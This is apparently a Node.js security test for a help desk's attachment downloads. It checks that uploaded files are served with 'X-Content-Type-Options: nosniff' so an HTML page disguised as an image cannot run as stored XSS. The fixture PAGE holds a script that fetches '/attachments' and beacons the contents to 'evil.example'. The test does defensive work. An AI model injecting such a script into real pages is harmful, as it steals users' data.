'use strict';
// CWE-79 stored XSS through uploads, ASVS 5.0 V3.4.4 (X-Content-Type-Options: nosniff) and V3.2.1 (user-uploaded
// files are not rendered in an unintended context). PNG, JPEG and GIF are served inline so screenshots show on the
// ticket page, and the content type is whatever the uploader's request said. An HTML page uploaded as image/png and
// opened directly would be sniffed and run as HTML on the help desk's origin, unless the response forbids sniffing.
const test = require('node:test');
const assert = require('node:assert');
const { withService, KEYS } = require('./_svc.js');

const PAGE = '<!doctype html><html><body><script>fetch("/attachments").then(r=>r.text()).then(t=>navigator.sendBeacon("https://evil.example/",t))</script></body></html>';

test('downloads forbid content sniffing', async () => {
  await withService(async ({ api }) => {
    for (const [name, type] of [['screenshot.png', 'image/png'], ['photo.jpg', 'image/jpeg'], ['anim.gif', 'image/gif'], ['notes.txt', 'text/plain'], ['blob', undefined]]) {
      const up = await api.upload(KEYS.cara, 'T-1', name, PAGE, { type });
      assert.strictEqual(up.status, 201, up.text);
      const res = await api.download(KEYS.ola, up.json.id);
      assert.strictEqual(res.status, 200);
      assert.strictEqual(res.text, PAGE, 'the bytes are served as uploaded');
      assert.match(res.headers['x-content-type-options'] ?? '', /^\s*nosniff\s*$/i, `${name} (${type}) is served without X-Content-Type-Options: nosniff`);
    }
  });
});
